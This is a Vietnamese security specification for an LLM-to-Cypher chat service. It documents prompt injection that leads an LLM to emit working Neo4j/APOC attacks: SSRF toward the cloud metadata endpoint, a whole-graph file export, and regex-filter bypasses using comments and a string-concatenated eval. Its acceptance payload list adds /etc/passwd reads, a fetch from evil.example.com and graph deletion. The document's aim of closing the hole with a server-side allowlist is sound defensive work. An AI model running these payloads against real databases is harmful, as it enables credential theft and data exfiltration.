# Đặc tả bài toán: biên tin cậy cho Cypher do LLM sinh

> **Chưa quen thuật ngữ?** Xem [từ điển thuật ngữ](../THUAT-NGU.md) — giải thích các từ tiếng Anh dùng trong tài liệu này, kèm ví dụ có thật trong repo.

Ngày: 2026-08-01
Trạng thái: **đặc tả bài toán — chưa chọn giải pháp**
Liên quan: `2026-08-01-clean-arch-conformance-design.md` (spec A, đang thực hiện)

> Đây là **đặc tả bài toán**, không phải bản thiết kế. Nó mô tả lỗ hổng, bằng chứng,
> ràng buộc và tiêu chí nghiệm thu. Phần chọn giải pháp để mở ở mục 8.

---

## 1. Vì sao đây là một dự án riêng

Spec A có nhiệm vụ đưa code về đúng chuẩn `ai-clean-arch`. Trong lúc thực hiện, review
phát hiện một lỗ hổng bảo mật **có sẵn từ trước**, không do refactor tạo ra. Ba vòng cố
sửa nó bên trong spec A đều thất bại, vì hai bài toán khác nhau về bản chất:

| | Spec A — conformance | Spec B — bài toán này |
|---|---|---|
| Tiêu chí xong | Checklist skill, pytest xanh | Payload đối kháng phải fail trên DB thật |
| Phạm vi | `src/` | `docker-compose.yml`, config Neo4j, có thể gỡ APOC |
| Cách verify | Unit test | Khai thác thật, rồi chứng minh đã bịt |

Finding #11 của spec A ("chuyển `_assert_read_only` xuống domain") là sửa **chỗ đặt** và
nó đúng. Lỗ hổng nằm cạnh nó là bài toán này.

---

## 2. Luồng bị tấn công

```
Người dùng nhập câu hỏi tự nhiên
        ↓
LLM (Gemini) sinh ra một câu Cypher
        ↓
Bộ lọc ứng dụng (_assert_read_only)          ← lớp 1
        ↓
Neo4j read transaction (RoutingControl.READ)  ← lớp 2
        ↓
Thực thi trên Neo4j
```

**LLM vừa đọc input người dùng vừa viết câu truy vấn.** Nên người dùng điều khiển gián
tiếp được nội dung câu lệnh chạy vào database — đây là prompt injection, không phải SQL
injection cổ điển. Không có tham số hoá nào áp dụng được: bản thân *toàn bộ câu lệnh* là
nội dung do model sinh.

File liên quan:
- `services/chat-service/src/features/knowledge_graph/ai/agents/langgraph/chat_nodes.py` — `_assert_read_only`, luật đang chạy thật
- `services/chat-service/src/features/knowledge_graph/infrastructure/repositories/neo4j_read_only_query_service.py` — lớp 2
- `docker-compose.yml:18-23` — cấu hình Neo4j và APOC

---

## 3. Bằng chứng: hai khai thác đã chạy thật

Cả hai do reviewer thực hiện trên container `knowledge_graph_builder-neo4j-1`
(Neo4j 5.20 + APOC 5.20), không phải suy đoán.

### 3.1 SSRF từ phía server

```cypher
CALL apoc.load.jsonParams('http://127.0.0.1:1', {}, null) YIELD value RETURN value
```

Kết quả: `java.net.ConnectException: Connection refused`.

Lỗi "không kết nối được" chính là **bằng chứng request đã được gửi đi**. Nếu bị chặn
trước đó thì đã là lỗi khác. Đổi target thành `http://169.254.169.254/latest/meta-data/`
sẽ đọc được endpoint metadata của cloud — nơi thường chứa credential IAM của instance,
và nó **chỉ trả lời cho request phát ra từ bên trong hạ tầng**.

### 3.2 Ghi file tuỳ ý

```cypher
CALL apoc.export.csv.all('probe.csv', {}) YIELD file RETURN file
```

Kết quả: **ghi thật một file 28 dòng** (toàn bộ nội dung graph) vào thư mục import của
container. Reviewer đã dọn sạch sau khi kiểm.

### 3.3 Vì sao lớp 2 không đỡ được

`RoutingControl.READ` chỉ khiến Neo4j từ chối câu lệnh **mutate graph**. Hai procedure
trên không sửa graph — chúng gọi mạng và ghi filesystem. `EXPLAIN` xếp
`apoc.export.csv.all` là `READ_ONLY`. Nên lớp 2 cho qua.

---

## 4. Ba lớp bypass đã chứng minh — vì sao regex không thể là biên

Mỗi lần siết luật, review lại tìm ra một lớp mới. Đây là dữ liệu quan trọng nhất của
đặc tả này: nó cho thấy vấn đề không nằm ở chất lượng regex.

| Vòng | Luật | Bị vượt bằng | Xác nhận |
|---|---|---|---|
| 0 | `apoc.refactor` / `apoc.periodic` | `apoc.load.*`, `apoc.export.*` không có tên trong danh sách | Chạy thật |
| 1 | `\bAPOC\.` | Khoảng trắng: `apoc . load . jsonParams(...)` — parser Neo4j coi là vô nghĩa | Chạy thật |
| 2 | `\bCALL\b(?!\s*\{)` + `\bAPOC\s*\.` | Comment: `/**/` không phải whitespace | Chạy thật |

### 4.1 Đường vượt cuối cùng — hết cách vá

```cypher
RETURN apoc/**/.cypher.runFirstColumnSingle(
  'CA' + 'LL ' + 'apo' + 'c.load.jsonParams(' + "'" + 'http://127.0.0.1:1' + "'" + ', {}, null) YIELD value RETURN value',
  {}
) AS x
```

- `apoc.cypher.runFirstColumnSingle` là **function**, không phải procedure — gọi inline, không cần `CALL`.
- Nó nhận một **chuỗi và thực thi chuỗi đó như Cypher**.
- Chuỗi bên trong được ghép từ nhiều mảnh, nên trong văn bản thô **không tồn tại** chuỗi `CALL` hay `apoc` liền mạch nào để grep.
- Comment `/**/` phá nốt pattern `\bAPOC\s*\.` ở lời gọi ngoài.

Kết quả chạy thật: `ConnectException` — Neo4j đã ghép lại lúc runtime và thực thi.

**Kết luận:** so khớp văn bản không thắng được parser. Parser có comment, phép cộng
chuỗi, function tự eval, và Unicode. Mỗi thứ là một lớp bypass độc lập. Đây không phải
regex viết kém — đây là chọn sai loại control.

### 4.2 Những đường KHÔNG khai thác được (đã kiểm)

Ghi lại để không tốn công phòng thủ thừa:

- Zero-width space và homoglyph Cyrillic chèn vào `CALL` / `apoc`: vượt được regex, nhưng **parser Neo4j báo SyntaxError** trước khi chạy.
- `CALL db.createLabel(...)` với khoảng trắng: vượt regex, nhưng `EXPLAIN` xếp `WRITE_ONLY` nên lớp 2 chặn.
- `CALL apoc...` lồng bên trong một `CALL { }` subquery hợp lệ: bị chặn đúng.

---

## 5. Nguyên nhân gốc nằm ở cấu hình, không ở code

`docker-compose.yml:20-23` hiện tại:

```yaml
- NEO4J_apoc_export_file_enabled=true
- NEO4J_apoc_import_file_enabled=true
- NEO4J_apoc_import_file_use__neo4j__config=true
- NEO4J_PLUGINS=["apoc"]
```

**Chính `apoc_export_file_enabled=true` cho phép `apoc.export.csv.all` ghi file.**

Server-side là chỗ duy nhất chặn được thật: nếu procedure **không tồn tại** thì không
comment, không ghép chuỗi, không eval nào gọi tới nó được.

---

## 6. Ràng buộc

**R1 — `refresh_schema` cần APOC.** `langchain_neo4j/graphs/neo4j_graph.py:194` nêu đích
danh `apoc.meta.data()`. Gỡ APOC hoặc allowlist quá chặt sẽ làm luồng chat gãy hoàn
toàn (không đọc được schema → không sinh được Cypher).

**R2 — Neo4j 5.20 Community Edition không có RBAC.** Không tạo được user chỉ-đọc riêng.
Đây là lý do code hiện tại phải dựa vào access mode của transaction, đã ghi trong
docstring của `Neo4jReadOnlyQueryService`.

**R3 — Hợp đồng wire với `chat-ui` không được đổi.** `services/chat-ui/app.py` không sửa.

**R4 — `ingest-service` cần quyền ghi.** Nó `MERGE` node và edge. Mọi ràng buộc chỉ-đọc
chỉ áp cho đường chat, không áp cho ingest. Hai service dùng chung một instance Neo4j.

---

## 7. Yêu cầu — mô tả theo tính chất, không theo cách cài đặt

Cố ý **không** viết sẵn regex hay config. Bản sửa nào đạt được các tính chất dưới đây và
qua được bộ payload ở mục 9 đều hợp lệ.

**T1.** Một câu Cypher do LLM sinh không được khiến Neo4j **phát request mạng ra ngoài**,
bất kể viết kiểu gì.

**T2.** Một câu Cypher do LLM sinh không được **đọc hoặc ghi filesystem** của container
Neo4j, bất kể viết kiểu gì.

**T3.** Một câu Cypher do LLM sinh không được **sửa dữ liệu hoặc schema** của graph.

**T4.** Ba tính chất trên phải đúng **kể cả khi bộ lọc ứng dụng bị vượt hoàn toàn**. Nói
cách khác: biên bảo mật không được nằm ở việc so khớp văn bản.

**T5.** Luồng chat vẫn hoạt động: đọc được schema, sinh được Cypher, truy vấn ra kết quả,
trả lời được. Có test end-to-end chứng minh.

**T6.** `ingest-service` vẫn ghi được vào graph (ràng buộc R4).

**T7.** Không chặn oan Cypher đọc hợp lệ — xem danh sách must-allow ở mục 9.

---

## 8. Các phương án và đánh đổi — **cần quyết**

### P1 — Allowlist procedure ở tầng Neo4j

```yaml
- NEO4J_dbms_security_procedures_allowlist=apoc.meta.data
- NEO4J_dbms_security_procedures_unrestricted=
- NEO4J_apoc_export_file_enabled=false
- NEO4J_apoc_import_file_enabled=false
```

Chỉ `apoc.meta.data` tồn tại; mọi APOC khác không gọi được.

| Ưu | Nhược |
|---|---|
| Sửa 4 dòng, không đụng code | **Chưa verify** allowlist có làm `refresh_schema` gãy không |
| Parser-independent — không lách được | Phụ thuộc vào việc đặt đúng tên biến config của Neo4j 5.20 |
| Không ảnh hưởng ingest-service | Vẫn còn `apoc.meta.data` trong bề mặt tấn công (đọc metadata, ít rủi ro) |

### P2 — Gỡ APOC hẳn

```yaml
- NEO4J_PLUGINS=[]
```

| Ưu | Nhược |
|---|---|
| Mạnh nhất — bề mặt tấn công bằng 0 | `refresh_schema` gãy, phải tự viết đọc schema bằng `SHOW`/`db.schema.visualization` |
| Không phụ thuộc tên biến config | **Cần kiểm** `ingest-service` có dùng APOC không (`langchain_neo4j` có `apoc.merge.node` trong code) |

### P3 — Tách instance Neo4j cho chat và ingest

Chat dùng một instance không có APOC; ingest dùng instance có. Hoặc dùng Neo4j Enterprise
để có RBAC thật.

| Ưu | Nhược |
|---|---|
| Tách biệt triệt để nhất | Chi phí hạ tầng, đồng bộ dữ liệu, hoặc phí license Enterprise |

**Khuyến nghị:** thử **P1 trước** vì rẻ nhất. Nếu R1 gãy (allowlist làm hỏng
`refresh_schema`) thì cân nhắc P2 kèm việc tự viết đọc schema. P3 chỉ khi hai cái đầu
không đủ.

**Bộ lọc ứng dụng giữ hay bỏ?** Đề xuất giữ như **defence-in-depth**, nhưng ghi rõ trong
code rằng nó *không* phải biên bảo mật, và **không** tiếp tục siết nó bằng regex phức tạp
hơn. Luật hiện tại (chặn 6 từ khoá ghi) đủ để bắt lỗi vô ý của LLM; chống tấn công có chủ
đích là việc của tầng server.

---

## 9. Tiêu chí nghiệm thu — bộ payload đối kháng

Bản sửa **phải** chạy được toàn bộ danh sách này trên Neo4j thật, không phải trên mock.

### 9.1 Phải bị chặn (hoặc procedure không tồn tại)

```cypher
-- SSRF, đã khai thác được
CALL apoc.load.jsonParams('http://127.0.0.1:1', {}, null) YIELD value RETURN value
CALL apoc.load.json('http://169.254.169.254/latest/meta-data/') YIELD value RETURN value
CALL apoc.load.xml('file:///etc/passwd') YIELD value RETURN value
CALL apoc.load.jdbc('jdbc:...', 'SELECT 1') YIELD row RETURN row

-- Ghi file, đã khai thác được
CALL apoc.export.csv.all('exfil.csv', {}) YIELD file RETURN file
CALL apoc.export.json.all('exfil.json', {}) YIELD file RETURN file

-- Biến thể khoảng trắng (parser Neo4j chấp nhận)
CALL apoc . load . jsonParams ( 'http://127.0.0.1:1' , {} , null ) YIELD value RETURN value
CALL apoc . export . csv . all ( 'x.csv' , {} ) YIELD file RETURN file

-- Biến thể comment
LOAD/**/CSV FROM 'http://127.0.0.1:1/x' AS row RETURN row
CALL/**/apoc.load.json('http://127.0.0.1:1/') YIELD value RETURN value
RETURN apoc/**/.text.join(['a','b'], ',')

-- Function tự eval Cypher, ghép chuỗi để không có token liền mạch
RETURN apoc/**/.cypher.runFirstColumnSingle('CA' + 'LL ' + 'apo' + 'c.load.jsonParams(' + "'" + 'http://127.0.0.1:1' + "'" + ', {}, null) YIELD value RETURN value', {}) AS x
CALL apoc.cypher.doIt('CREATE (n:Injected) RETURN n', {}) YIELD value RETURN value

-- Ghi graph
MATCH (n) DETACH DELETE n
CREATE (n:Injected) RETURN n
MATCH (n) SET n.owned = true RETURN n

-- Schema và quản trị
CALL db.createLabel('Injected')
CALL dbms.listConfig() YIELD name RETURN name

-- LOAD CSV
LOAD CSV FROM 'file:///etc/passwd' AS row RETURN row
LOAD CSV WITH HEADERS FROM 'https://evil.example.com/x.csv' AS row RETURN row
```

### 9.2 Phải chạy được bình thường

```cypher
MATCH (n) RETURN n LIMIT 10
MATCH (n:Technology) WHERE n.id = 'Kubeflow' RETURN n.id ORDER BY n.id LIMIT 10
MATCH (a)-[r:BUILT_ON]->(b) RETURN a.id, type(r), b.id
CALL { MATCH (n) RETURN n } RETURN count(n)
MATCH (n) RETURN n.db.host, n.db_version, n.dbname
MATCH (n:SETTINGS) RETURN n.createdBy
MATCH (n:Call) RETURN n
MATCH (n)-[:CALL]->(m) RETURN m
UNWIND [1,2,3] AS x RETURN x
MATCH (n) WITH n LIMIT 5 RETURN n
```

Hai dòng `Call` / `:CALL` có chủ đích: một knowledge graph tổng quát hoàn toàn có thể có
loại thực thể tên `Call` (tổng đài, nhật ký liên lạc). Bất kỳ luật nào chặn oan chúng là
hồi quy chức năng.

### 9.3 Phải chứng minh, không phải tuyên bố

- Chạy `docker compose up -d`, chạy **từng** payload mục 9.1 qua `cypher-shell`, ghi lại output thật.
- Với payload ghi file: kiểm thư mục import **trước và sau**, chứng minh không có file mới.
- Với payload SSRF: dùng target chắc chắn đóng (`127.0.0.1:1`) và phân biệt rõ *"procedure không tồn tại"* với *"đã gửi request nhưng bị từ chối"* — chỉ cái đầu mới là đã bịt.
- Chạy toàn bộ mục 9.2, xác nhận không có câu nào bị chặn oan.
- Chạy luồng chat end-to-end qua `chat-ui` (T5) và một lượt ingest (T6).
- Dọn sạch mọi artifact tạo ra trong lúc kiểm, và ghi lại đã tạo/xoá những gì.

---

## 10. Những điều CHƯA verify

Ghi rõ để người thực hiện không tin nhầm:

- Tên biến môi trường chính xác của Neo4j 5.20 cho allowlist (`NEO4J_dbms_security_procedures_allowlist`) — cần đối chiếu tài liệu và kiểm bằng `CALL dbms.listConfig()`.
- Allowlist chỉ `apoc.meta.data` có đủ cho `refresh_schema` của `langchain-neo4j` không.
- `apoc.import.file.enabled=false` có chặn được `apoc.load.json` với URL `http://` không, hay flag đó chỉ áp cho `file://`. **Nghi ngờ là không đủ** — nên allowlist mới là control chính, không phải hai flag file.
- `ingest-service` có phụ thuộc APOC không (`langchain_neo4j` có `apoc.merge.node` trong source, nhưng chưa rõ đường code hiện tại có chạm tới).

---

## 11. Mức độ khẩn và cổng chặn

Trên máy local, SSRF gần như vô hại. Trên cloud, cùng payload đó đọc được endpoint
metadata và lấy credential IAM của instance. Đây là bước nhảy về mức độ.

**Đề xuất cổng chặn:** không merge nhánh `refactor/clean-arch-conformance` lên môi trường
public khi mục 9 chưa xanh. Nếu đã có instance chạy trên cloud thì việc này cần làm ngay,
độc lập với branch.

---

## 12. Ngoài phạm vi

- Chống prompt injection ở tầng LLM (khó và không đáng tin làm biên bảo mật — giả định LLM **sẽ** sinh ra câu lệnh độc hại).
- Rate limit, authn/authz cho endpoint chat.
- Kiểm duyệt nội dung câu trả lời.
- Nâng lên Neo4j Enterprise để có RBAC (nêu ở P3 nhưng không khuyến nghị cho vòng này).
- Refactor kiến trúc — thuộc spec A.
